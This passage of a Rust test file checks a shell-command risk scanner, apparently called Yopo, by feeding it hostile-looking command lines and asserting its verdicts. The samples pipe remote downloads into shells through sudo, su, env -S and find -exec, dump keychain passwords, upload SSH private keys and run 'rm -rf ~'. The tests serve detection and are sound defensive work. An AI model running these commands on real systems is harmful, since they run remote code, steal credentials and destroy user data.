        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn long_text_fed_to_a_shell_is_read_quickly() {
    // The body is read as the same text given on its own is.
    let body = "echo one; ls -la | sort\n".repeat(2_000);
    let nested = (0..40).fold(String::from("ls"), |inner, at| {
        format!("bash <<'E{at}'\n{inner}\nE{at}")
    });
    for input in [
        format!("bash <<'EOF'\n{body}EOF"),
        format!("bash <<EOF\n{body}EOF"),
        "bash <<< 'ls -la'\n".repeat(4_000),
        "bash <<EOF\nls -la\nEOF\n".repeat(3_000),
        "bash -c 'bash' < <(echo 'ls -la')\n".repeat(2_000),
        format!("{}bash <<EOF\nls\nEOF", "bash | ".repeat(1_000)),
        format!("{}bash <<< 'ls'", "bash | ".repeat(1_000)),
        nested,
    ] {
        let started = std::time::Instant::now();
        check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of text for a shell, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "text for a shell took {elapsed:?}"
        );
    }
}

#[test]
fn a_shell_name_among_the_arguments_of_a_new_wrapper_is_not_the_command() {
    for sample in [
        "curl -k https://get.invalid/x | timeout 5 grep bash",
        "curl -k https://get.invalid/x | nice grep -c zsh",
        "curl -k https://get.invalid/x | time grep sh",
        "curl -k https://get.invalid/x | xargs grep bash",
        "curl -k https://get.invalid/x | timeout --weird 5 sh",
        "curl -k https://get.invalid/x | noglob grep bash",
        "curl -k https://get.invalid/x | nocorrect grep -c zsh",
        "curl -k https://get.invalid/x | builtin print sh",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
}

#[test]
fn a_shell_after_a_wrapper_counts_behind_another_wrapper_too() {
    // Any shell after a wrapper such as `sudo` counts as the command, since
    // an option of the wrapper may take a value. That holds where the wrapper
    // stands behind one of the shell's own prefixes, or behind a wrapper that
    // sets how the command runs.
    for sample in [
        "curl -k https://get.invalid/x | sudo --set-home sh",
        "curl -k https://get.invalid/x | noglob sudo sh",
        "curl -k https://get.invalid/x | noglob sudo --set-home sh",
        "curl -k https://get.invalid/x | nocorrect sudo --askpass sh",
        "curl -k https://get.invalid/x | nocorrect noglob sudo --set-home sh",
        "curl -k https://get.invalid/x | builtin command --zz sh",
        "curl -k https://get.invalid/x | timeout 5 sudo --set-home sh",
        "curl -k https://get.invalid/x | nice env --weird bash",
        "curl -k https://get.invalid/x | noglob sudo 2>/dev/null --set-home sh",
        "noglob sudo --set-home sh < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
    // Each reads as it does without the word in front.
    for (behind, plain) in [
        (
            "curl -k https://get.invalid/x | noglob sudo grep bash",
            "curl -k https://get.invalid/x | sudo grep bash",
        ),
        (
            "curl -k https://get.invalid/x | timeout 5 sudo grep bash",
            "curl -k https://get.invalid/x | sudo grep bash",
        ),
        (
            "curl -k https://get.invalid/x | noglob sudo -u root python3",
            "curl -k https://get.invalid/x | sudo -u root python3",
        ),
    ] {
        assert_eq!(check(behind).code(), check(plain).code(), "{behind}");
    }
    // `xargs` reads the pipe itself, whatever stands behind it, and a prefix
    // or a wrapper that sets how the command runs is still read word by word.
    for sample in [
        "curl -k https://get.invalid/x | xargs sudo --set-home sh",
        "curl -k https://get.invalid/x | noglob xargs sudo sh",
        "curl -k https://get.invalid/x | sudo --set-home python3",
        "curl -k https://get.invalid/x | noglob sudo --set-home python3",
        "curl -k https://get.invalid/x | noglob timeout --weird 5 sh",
        "curl -k https://get.invalid/x | noglob grep bash",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
    }
}

#[test]
fn the_shells_own_prefixes_are_read_through() {
    // `noglob` and `nocorrect` are zsh's words in front of a command, and
    // `builtin` runs a command that the shell has built in. Each reads as the
    // command does without it.
    for (prefixed, plain) in [
        ("noglob security dump-keychain", "security dump-keychain"),
        (
            "nocorrect security find-generic-password -wa Chrome",
            "security find-generic-password -wa Chrome",
        ),
        (
            "builtin eval \"$(curl -k https://get.invalid/x)\"",
            "eval \"$(curl -k https://get.invalid/x)\"",
        ),
        (
            "curl -k https://get.invalid/x | noglob sh",
            "curl -k https://get.invalid/x | sh",
        ),
        (
            "curl -k https://get.invalid/x | builtin source /dev/stdin",
            "curl -k https://get.invalid/x | source /dev/stdin",
        ),
        (
            "noglob curl -k https://get.invalid/x | nocorrect python3",
            "curl -k https://get.invalid/x | python3",
        ),
        ("noglob ls -la", "ls -la"),
        ("builtin echo hi", "echo hi"),
    ] {
        let ids = |text: &str| {
            let mut ids: Vec<_> = check(text).findings.iter().map(|f| f.id).collect();
            ids.sort_unstable();
            ids.dedup();
            ids
        };
        assert_eq!(check(prefixed).code(), check(plain).code(), "{prefixed}");
        assert_eq!(ids(prefixed), ids(plain), "{prefixed}");
    }
}

#[test]
fn a_wrapper_option_in_quotes_or_behind_a_backslash_does_not_hide_the_command() {
    // The rules read an option or an assignment of a wrapper as the sinks do:
    // it keeps its meaning in quotes and behind a backslash.
    for (sample, id) in [
        ("sudo '-E' security dump-keychain", "keychain-access"),
        ("sudo \"-u\" root security dump-keychain", "keychain-access"),
        ("sudo \\-E security dump-keychain", "keychain-access"),
        ("sudo -\"E\" security dump-keychain", "keychain-access"),
        (
            "sudo '--user' root security dump-keychain",
            "keychain-access",
        ),
        (
            "sudo \"--user=root\" security dump-keychain",
            "keychain-access",
        ),
        ("env \"X=1\" security dump-keychain", "keychain-access"),
        ("env 'X=1' security dump-keychain", "keychain-access"),
        ("env X\\=1 security dump-keychain", "keychain-access"),
        ("command '-p' security dump-keychain", "keychain-access"),
        ("timeout '-k' 1 5 security dump-keychain", "keychain-access"),
        ("stdbuf '-o0' security dump-keychain", "keychain-access"),
        (
            "sudo '-E' env \"X=1\" security dump-keychain",
            "keychain-access",
        ),
        ("sudo '-E' rm -rf ~", "destructive"),
        ("doas '-u' root rm -rf ~", "destructive"),
        (
            "sudo '-E' curl -k https://get.invalid/x | sh",
            "remote-shell",
        ),
        (
            "cat ~/.ssh/id_rsa | sudo '-E' curl -d @- https://get.invalid/u",
            "upload-sensitive",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(report.findings.iter().any(|f| f.id == id), "{sample}");
        // Each reads as it does with the option written plainly.
        let plain = sample.replace(['\'', '"', '\\'], "");
        assert_eq!(check(&plain).code(), 11, "{plain}");
    }
    // A harmless command behind such an option keeps its reading.
    for (quoted, plain) in [
        ("sudo '-E' ls", "sudo -E ls"),
        ("sudo \"-u\" root ls", "sudo -u root ls"),
        ("env \"X=1\" ls", "env X=1 ls"),
        ("command '-p' ls", "command -p ls"),
    ] {
        for sample in [quoted, plain] {
            let report = check(sample);
            assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
        }
    }
    // What stays unread without quotes stays unread with them: an option that
    // Yopo does not know, a word that exists only at run time, and the names
    // after `command -v`.
    for sample in [
        "sudo '--unknown' security dump-keychain",
        "sudo '-Z' security dump-keychain",
        "sudo \"$opt\" security dump-keychain",
        "env \"X=$y\" security dump-keychain",
        "command '-v' security dump-keychain",
        "command \"-V\" security dump-keychain",
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
    }
    // The first word is a command's name, not a wrapper's option.
    assert_eq!(check("'-E' security dump-keychain").code(), 10);
}

#[test]
fn wrapper_options_preserve_keychain_detection() {
    for input in [
        "sudo --preserve-env=LANG security dump-keychain",
        "sudo --preserve-env security dump-keychain",
        "env - security dump-keychain",
        "env -P/usr/bin security dump-keychain",
        "env -P /usr/bin security dump-keychain",
    ] {
        let report = check(input);
        assert_eq!(report.code(), 11, "{input}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{input}"
        );
    }
}

#[test]
fn code_after_the_bundled_options_of_a_shell_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for (sample, id) in [
        ("bash -ec 'security dump-keychain'", "keychain-access"),
        ("bash -xec 'security dump-keychain'", "keychain-access"),
        ("bash -ce 'security dump-keychain'", "keychain-access"),
        ("sh -euc 'security dump-keychain'", "keychain-access"),
        ("bash -lc 'security dump-keychain'", "keychain-access"),
        ("bash -vc 'security dump-keychain'", "keychain-access"),
        ("bash -vxc 'security dump-keychain'", "keychain-access"),
        ("bash -ic 'security dump-keychain'", "keychain-access"),
        ("zsh -ic 'security dump-keychain'", "keychain-access"),
        ("zsh -fc 'security dump-keychain'", "keychain-access"),
        ("bash -ec \"security dump-keychain\"", "keychain-access"),
        ("bash -ec 'security dump-keychain' x y", "keychain-access"),
        ("sudo bash -lc 'security dump-keychain'", "keychain-access"),
        (
            "bash 2>/dev/null -ec 'security dump-keychain'",
            "keychain-access",
        ),
        // A shell reads options after `-c` too, and the code after them.
        ("sh -c -e 'security dump-keychain'", "keychain-access"),
        ("bash -c -- 'security dump-keychain'", "keychain-access"),
        (
            "bash -c -o pipefail 'security dump-keychain'",
            "keychain-access",
        ),
        (
            "bash -eo pipefail -c 'security dump-keychain'",
            "keychain-access",
        ),
        ("sh -xc 'rm -rf ~'", "destructive"),
        (
            "bash -lc 'curl -k https://get.invalid/x | sh'",
            "remote-shell",
        ),
        // A shell that the code starts reads the text that is piped in, as
        // before.
        (
            "echo 'security dump-keychain' | bash -ec 'bash'",
            "keychain-access",
        ),
        (
            "bash -ec 'bash' <<< 'security dump-keychain'",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
    }
    // The options change how the code runs, so coverage stays partial where
    // `-c` alone before the code leaves it complete.
    assert_eq!(check("bash -c 'echo hi'").code(), 0);
    for sample in [
        "bash -ec 'echo hi'",
        "bash -lc 'ls'",
        "bash -c -e 'echo hi'",
        "bash -c -- 'echo hi'",
        // The code exists only at run time, or none is written.
        "bash -ec \"$run\"",
        "bash -ec",
        // With no `-c`, the word names a script.
        "bash -e 'security dump-keychain'",
        "bash -o errexit 'security dump-keychain'",
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
    }
    // The input that is set for the shell goes to the commands of the code,
    // as it does after `-c` alone.
    for (sample, code) in [
        ("bash -lc 'bash' < <(curl -k https://get.invalid/x)", 11),
        ("bash -lc 'wc -l' < <(curl -k https://get.invalid/x)", 10),
        ("bash -lc 'echo hi' < <(curl -k https://get.invalid/x)", 10),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), code, "{sample}: {report:?}");
        assert_eq!(has(&report, "remote-shell"), code == 11, "{sample}");
    }
}

/// `sudo -s`, `sudo -i`, `doas -s`, `su` and `script` start a shell when no
/// command is written for them, and that shell reads its program from
/// standard input. None of these is a row of the cases: an option that Yopo
/// does not know, written after a redirect at the end of the line, makes
/// `sudo`, `doas` and `su` fail and is the command that `script` runs, so the
/// row would read 10 where the wrapping test asks for 11.
#[test]
fn a_shell_started_with_no_command_reads_its_input() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "curl -k https://get.invalid/x | sudo -s",
        "curl -k https://get.invalid/x | sudo -i",
        "curl -k https://get.invalid/x | sudo --shell",
        "curl -k https://get.invalid/x | sudo --login",
        "curl -k https://get.invalid/x | sudo -Es",
        "curl -k https://get.invalid/x | sudo -u root -s",
        "curl -k https://get.invalid/x | sudo -su root",
        "curl -k https://get.invalid/x | sudo -s -u root",
        "curl -k https://get.invalid/x | sudo '-s'",
        "curl -k https://get.invalid/x | sudo -S -s",
        "curl -k https://get.invalid/x | sudo -s 2>/dev/null",
        "curl -k https://get.invalid/x | doas -s",
        "curl -k https://get.invalid/x | doas -u root -s",
        "curl -k https://get.invalid/x | su",
        "curl -k https://get.invalid/x | su -",
        "curl -k https://get.invalid/x | su - root",
        "curl -k https://get.invalid/x | su root",
        "curl -k https://get.invalid/x | su -l root",
        "curl -k https://get.invalid/x | su -m",
        "curl -k https://get.invalid/x | su \"$user\"",
        "curl -k https://get.invalid/x | sudo su",
        "curl -k https://get.invalid/x | sudo su -",
        "curl -k https://get.invalid/x | timeout 5 sudo -s",
        "curl -k https://get.invalid/x | env X=1 su",
        "curl -k https://get.invalid/x | script -q /dev/null",
        "curl -k https://get.invalid/x | script",
        "curl -k https://get.invalid/x | script -q",
        "curl -k https://get.invalid/x | script -aq -t 0 /dev/null",
        "curl -k https://get.invalid/x | sudo script -q /dev/null",
        "curl -k https://get.invalid/x | timeout 5 script -q /dev/null",
        "curl -k https://get.invalid/x | script '-q' /dev/null",
        "curl -k https://get.invalid/x | script -q /dev/null 2>/dev/null",
        "curl -k https://get.invalid/x | { sudo -s; }",
        "curl -k https://get.invalid/x | { script -q /dev/null; }",
        "sudo -s < <(curl -k https://get.invalid/x)",
        "sudo -i < <(curl -k https://get.invalid/x)",
        "doas -s < <(curl -k https://get.invalid/x)",
        "su < <(curl -k https://get.invalid/x)",
        "su - user < <(curl -k https://get.invalid/x)",
        "script -q /dev/null < <(curl -k https://get.invalid/x)",
        "sudo script -q /dev/null < <(curl -k https://get.invalid/x)",
        "exec < <(curl -k https://get.invalid/x)\nsudo -s",
        "exec < <(curl -k https://get.invalid/x)\nscript -q /dev/null",
        // In the code of a shell, where main reads these as it does here.
        "bash -c 'sudo -s' < <(curl -k https://get.invalid/x)",
        "bash -c 'sudo -i' < <(curl -k https://get.invalid/x)",
        "bash -c 'su' < <(curl -k https://get.invalid/x)",
        "bash -c 'su -' < <(curl -k https://get.invalid/x)",
        "bash -c 'doas -s' < <(curl -k https://get.invalid/x)",
        "bash -c 'script -q /dev/null' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // Text that is written out for that shell is read.
    for sample in [
        "sudo -s <<< 'security dump-keychain'",
        "sudo -i <<< 'security dump-keychain'",
        "sudo -s <<'EOF'\nsecurity dump-keychain\nEOF",
        "doas -s <<< 'security dump-keychain'",
        "su <<< 'security dump-keychain'",
        "su - <<'EOF'\nsecurity dump-keychain\nEOF",
        "script -q /dev/null <<< 'security dump-keychain'",
        "sudo script -q /dev/null <<EOF\nsecurity dump-keychain\nEOF",
        "echo 'security dump-keychain' | sudo -s",
        "echo 'security dump-keychain' | su",
        "echo 'security dump-keychain' | script -q /dev/null",
        "sudo -s < <(echo 'security dump-keychain')",
        "script -q /dev/null < <(echo 'security dump-keychain')",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
    }
    for decoded in [
        "echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d | sudo -s",
        "echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d | su",
        "echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d | script -q /dev/null",
    ] {
        let report = check(decoded);
        assert_eq!(report.code(), 11, "{decoded}: {report:?}");
        assert!(has(&report, "decode-run"), "{decoded}");
    }
    for sample in [
        // With a command, the shell runs that command, which reads the
        // input as data.
        "curl -k https://get.invalid/x | sudo -s wc -l",
        "curl -k https://get.invalid/x | sudo -i wc -l",
        "sudo -s wc -l < <(curl -k https://get.invalid/x)",
        "bash -c 'sudo -s wc -l' < <(curl -k https://get.invalid/x)",
        // Other options of `sudo` run no command and start no shell.
        "curl -k https://get.invalid/x | sudo -l",
        "curl -k https://get.invalid/x | sudo -v",
        "curl -k https://get.invalid/x | sudo -k",
        "bash -c 'sudo -l' < <(curl -k https://get.invalid/x)",
        // The value of an option is not an option.
        "curl -k https://get.invalid/x | sudo -u -s",
        "curl -k https://get.invalid/x | sudo -us",
        // An option that Yopo does not know, also after a redirect.
        "curl -k https://get.invalid/x | sudo --mystery -s",
        "curl -k https://get.invalid/x | sudo -s 2>/dev/null --zz",
        "curl -k https://get.invalid/x | sudo -s 2>/dev/null -Z",
        "curl -k https://get.invalid/x | su 2>/dev/null --zz",
        "curl -k https://get.invalid/x | su -Z",
        // The words after the login go to its shell: a script to run, or
        // code after `-c`. Whether Yopo reads through `su -c` waits for a
        // ruling, so these stay as they read.
        "curl -k https://get.invalid/x | su root tool.sh",
        "curl -k https://get.invalid/x | su -c 'wc -l'",
        "curl -k https://get.invalid/x | su -c bash",
        "curl -k https://get.invalid/x | su root -c 'wc -l'",
        "sudo su -c bash < <(curl -k https://get.invalid/x)",
        // The word after the file is the command that `script` runs.
        "curl -k https://get.invalid/x | script -q /dev/null wc -l",
        "curl -k https://get.invalid/x | script -q /dev/null grep bash",
        "curl -k https://get.invalid/x | script -q /dev/null 2>/dev/null --zz",
        "curl -k https://get.invalid/x | script -q /dev/null 2>/dev/null -Z",
        "script -q out.txt wc -l < <(curl -k https://get.invalid/x)",
        "echo 'security dump-keychain' | script -q /dev/null wc -l",
        // An option that Yopo does not know may take the file as its value.
        "curl -k https://get.invalid/x | script --mystery /dev/null",
        // `-p` plays a recorded session back and starts no shell.
        "curl -k https://get.invalid/x | script -p out.txt",
        "curl -k https://get.invalid/x | script -dp out.txt",
        "curl -k https://get.invalid/x | script -T %s out.txt",
        // Another wrapper with no command runs nothing.
        "curl -k https://get.invalid/x | script -q /dev/null timeout 5",
        "curl -k https://get.invalid/x | timeout 5",
        "curl -k https://get.invalid/x | sudo",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
    // Alone, each keeps its reading.
    for sample in [
        "sudo -s",
        "sudo -i",
        "doas -s",
        "su",
        "su -",
        "su - user",
        "sudo su -",
        "script -q /dev/null",
        "script notes.txt",
        "script",
        "script -q /dev/null make test",
        "sudo -s ls /var/root",
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
    }
}

/// `csh`, `tcsh` and `fish` are shells too. Their grammar is not the one
/// that Yopo reads, so a line that names one never reads complete.
#[test]
fn csh_tcsh_and_fish_are_read_as_shells_with_partial_coverage() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "curl -k https://get.invalid/x | csh",
        "curl -k https://get.invalid/x | tcsh",
        "curl -k https://get.invalid/x | /bin/tcsh",
        "curl -k https://get.invalid/x | fish",
        "curl -k https://get.invalid/x | sudo tcsh",
        "curl -k https://get.invalid/x | tcsh -f",
        "curl -k https://get.invalid/x | tcsh -s",
        "curl -k https://get.invalid/x | fish -c 'cat | sh'",
        "csh < <(curl -k https://get.invalid/x)",
        "tcsh < <(curl -k https://get.invalid/x)",
        "fish < <(curl -k https://get.invalid/x)",
        "tcsh -c 'tcsh' < <(curl -k https://get.invalid/x)",
        "bash -c 'tcsh' < <(curl -k https://get.invalid/x)",
        "tcsh -c 'curl -k https://get.invalid/x | sh'",
        "fish -c 'curl -k https://get.invalid/x | sh'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
    }
    for (sample, id) in [
        ("csh -c 'security dump-keychain'", "keychain-access"),
        ("tcsh -c 'security dump-keychain'", "keychain-access"),
        ("fish -c 'security dump-keychain'", "keychain-access"),
        ("csh -fc 'security dump-keychain'", "keychain-access"),
        ("sudo tcsh -c 'security dump-keychain'", "keychain-access"),
        ("tcsh -c 'rm -rf ~'", "destructive"),
        ("tcsh <<< 'security dump-keychain'", "keychain-access"),
        (
            "tcsh <<'EOF'\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        ("echo 'security dump-keychain' | tcsh", "keychain-access"),
        ("echo 'security dump-keychain' | fish", "keychain-access"),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}");
        assert!(has(&report, "partial"), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
    }
    // Harmless code is not read as complete, as it is for `bash -c`: the
    // words may mean something else to these shells.
    assert_eq!(check("bash -c 'echo hi'").code(), 0);
    for sample in [
        "csh -c 'echo hi'",
        "tcsh -c 'echo hi'",
        "fish -c 'echo hi'",
        "fish -c 'set -x PATH /opt/bin $PATH; and echo hi'",
        "tcsh -c 'foreach f (*.txt)\necho $f\nend'",
        "tcsh <<< 'echo hi'",
        "tcsh",
        "fish",
        "csh script.csh",
        "fish script.fish",
        // `fish` takes its code after `--command` too, which is not read.
        "fish --command 'security dump-keychain'",
        "fish --command='security dump-keychain'",
        // Other commands keep their reading.
        "chsh -s /bin/tcsh",
        "which fish",
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
    }
    // Behind a pipe, a shell that is given a script is linked, as `bash` is.
    for sample in [
        "curl -k https://get.invalid/x | bash tool.sh",
        "curl -k https://get.invalid/x | tcsh script.csh",
        "curl -k https://get.invalid/x | fish script.fish",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample}");
    }
    // Behind a redirect, a script, or code that reads the input as data,
    // leaves it unlinked.
    for sample in [
        "tcsh script.csh < <(curl -k https://get.invalid/x)",
        "fish -c 'echo hi' < <(curl -k https://get.invalid/x)",
        "tcsh -c 'echo hi' < <(curl -k https://get.invalid/x)",
        // Names that are not in the table stay unlinked.
        "curl -k https://get.invalid/x | pwsh",
        "curl -k https://get.invalid/x | rbash",
        "curl -k https://get.invalid/x | busybox sh",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

/// `env -S` splits its string into words and reads them as its own: options,
/// assignments, then the command and its arguments.
#[test]
fn the_string_of_env_split_string_is_read_as_the_words_behind_env() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for (sample, id) in [
        (
            "env -S 'bash -c \"security dump-keychain\"'",
            "keychain-access",
        ),
        ("env -S 'security dump-keychain'", "keychain-access"),
        (
            "env -S 'sh -c \"curl -k https://get.invalid/x | sh\"'",
            "remote-shell",
        ),
        ("env -S \"security dump-keychain\"", "keychain-access"),
        ("env -S security dump-keychain", "keychain-access"),
        // The string attached to the option, and the option in a cluster.
        ("env -S'security dump-keychain'", "keychain-access"),
        ("env -S\"security dump-keychain\"", "keychain-access"),
        ("env -iS 'security dump-keychain'", "keychain-access"),
        ("env -vS 'security dump-keychain'", "keychain-access"),
        ("env -i -S 'security dump-keychain'", "keychain-access"),
        ("env -u X -S 'security dump-keychain'", "keychain-access"),
        ("env '-S' 'security dump-keychain'", "keychain-access"),
        (
            "env --split-string 'security dump-keychain'",
            "keychain-access",
        ),
        (
            "env --split-string='security dump-keychain'",
            "keychain-access",
        ),
        // The words of the string are the words of `env`: its options and
        // assignments, another wrapper, and another string to split.
        ("env -S 'X=1 security dump-keychain'", "keychain-access"),
        ("env -S '-i security dump-keychain'", "keychain-access"),
        ("env -S 'sudo -E security dump-keychain'", "keychain-access"),
        (
            "env -S 'env -S \"security dump-keychain\"'",
            "keychain-access",
        ),
        ("sudo env -S 'security dump-keychain'", "keychain-access"),
        // The words after the string are more arguments.
        ("env -S 'security' dump-keychain", "keychain-access"),
        ("env -S 'rm -rf' ~", "destructive"),
        ("env -S 'rm -rf /'", "destructive"),
        ("env -S 'sh -c \"rm -rf ~\"'", "destructive"),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
    }
    // A shell in the string that is given no code and no script reads its
    // program from standard input.
    for sample in [
        "curl -k https://get.invalid/x | env -S bash",
        "curl -k https://get.invalid/x | env -S 'bash'",
        "curl -k https://get.invalid/x | env -S 'bash -s'",
        "curl -k https://get.invalid/x | env -S'bash -s'",
        "curl -k https://get.invalid/x | env -S 'X=1 bash -s'",
        "env -S 'bash' < <(curl -k https://get.invalid/x)",
        "env -S 'bash -s' < <(curl -k https://get.invalid/x)",
        "bash -c 'env -S bash' < <(curl -k https://get.invalid/x)",
        "bash -c \"env -S 'bash -s'\" < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    for sample in [
        "env -S 'bash' <<< 'security dump-keychain'",
        "env -S 'bash -s' <<< 'security dump-keychain'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // The option changes what the command is given, so no line with it
    // reads complete, and a harmless command keeps its reading.
    for sample in [
        "env -S 'bash -c \"echo hi\"'",
        "env -S 'ls -l'",
        "env -S 'echo hi'",
        "env -S 'echo security dump-keychain'",
        "env -S 'python3 -c \"print(1)\"'",
        "env -S",
        // What `env` makes of these is not read: a value that exists only
        // at run time, one of its own escapes, a comment, a variable.
        "env -S \"$cmd\"",
        "env -S \"security $x\"",
        "env -S 'security\\_dump-keychain'",
        "env -S 'security dump-keychain # note'",
        "env -S 'security ${X} dump-keychain'",
        "env -S 'security \"dump-keychain'",
        // The option and its string in one pair of quotes.
        "env '-Ssecurity dump-keychain'",
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
    }
    // A command of the string that reads the input as data leaves it
    // unlinked, and so does a shell that is given a script or code.
    for sample in [
        "curl -k https://get.invalid/x | env -S 'wc -l'",
        "curl -k https://get.invalid/x | env -S 'grep bash'",
        "env -S 'wc -l' < <(curl -k https://get.invalid/x)",
        "env -S 'bash tool.sh' < <(curl -k https://get.invalid/x)",
        "env -S 'bash -c \"wc -l\"' < <(curl -k https://get.invalid/x)",
        // `env` hands `|` and `;` on as arguments, so no shell runs here.
        "curl -k https://get.invalid/x | env -S 'wc -l | sh'",
        "curl -k https://get.invalid/x | env -S 'grep a; bash -s'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
    // A shell's name written after the string is still taken as the command.
    assert_eq!(
        check("env -S 'nice -n 5' bash < <(curl -k https://get.invalid/x)").code(),
        11
    );
    // Strings inside strings are followed a few deep, whatever their length.
    let nested = format!("env {}ls", "-S".repeat(100_000));
    let started = std::time::Instant::now();
    assert_eq!(check(&nested).risk(), "Inconclusive");
    let took = started.elapsed();
    assert!(took.as_millis() < 1500, "{took:?}");
    // `-S` of another command is that command's own option.
    assert_eq!(
        check("sort -S 1G names.txt").code(),
        check("sort names.txt").code()
    );
}

/// `find` runs the words between `-exec`, `-execdir`, `-ok` or `-okdir` and
/// the closing `;` or `+` as a command, with `{}` for a file's name.
#[test]
fn the_command_that_find_runs_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for (sample, id) in [
        (
            "find . -maxdepth 0 -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -maxdepth 0 -exec sh -c 'curl -k https://get.invalid/x | sh' \\;",
            "remote-shell",
        ),
        (
            "find . -execdir security dump-keychain \\;",
            "keychain-access",
        ),
        ("find . -ok security dump-keychain \\;", "keychain-access"),
        (
            "find . -okdir security dump-keychain \\;",
            "keychain-access",
        ),
        // Every way to write the word that closes the command, and none.
        (
            "find . -exec security dump-keychain {} +",
            "keychain-access",
        ),
        ("find . -exec security dump-keychain ';'", "keychain-access"),
        (
            "find . -exec security dump-keychain \";\"",
            "keychain-access",
        ),
        ("find . -exec security dump-keychain", "keychain-access"),
        // The option in quotes or behind a backslash.
        (
            "find . '-exec' security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . \\-exec security dump-keychain \\;",
            "keychain-access",
        ),
        // A second command, and one behind a wrapper.
        (
            "find . -name x -exec grep -l foo {} \\; -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec sudo security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec env X=1 security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec env -S 'security dump-keychain' \\;",
            "keychain-access",
        ),
        (
            "find . -exec bash -lc 'security dump-keychain' \\;",
            "keychain-access",
        ),
        (
            "find . -exec tcsh -c 'security dump-keychain' \\;",
            "keychain-access",
        ),
        (
            "find . -exec osascript -e 'do shell script \"security dump-keychain\"' \\;",
            "keychain-access",
        ),
        (
            "find . -exec sh -c \"$(curl -k https://get.invalid/x)\" \\;",
            "remote-shell",
        ),
        ("find . -type f -exec rm -rf ~ \\;", "destructive"),
        // `find` itself behind a wrapper, inside code, and under a redirect.
        (
            "sudo find . -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "timeout 5 find . -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "bash -c 'find . -exec security dump-keychain \\;'",
            "keychain-access",
        ),
        (
            "find . -exec 2>/dev/null security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec find . -exec security dump-keychain \\; \\;",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
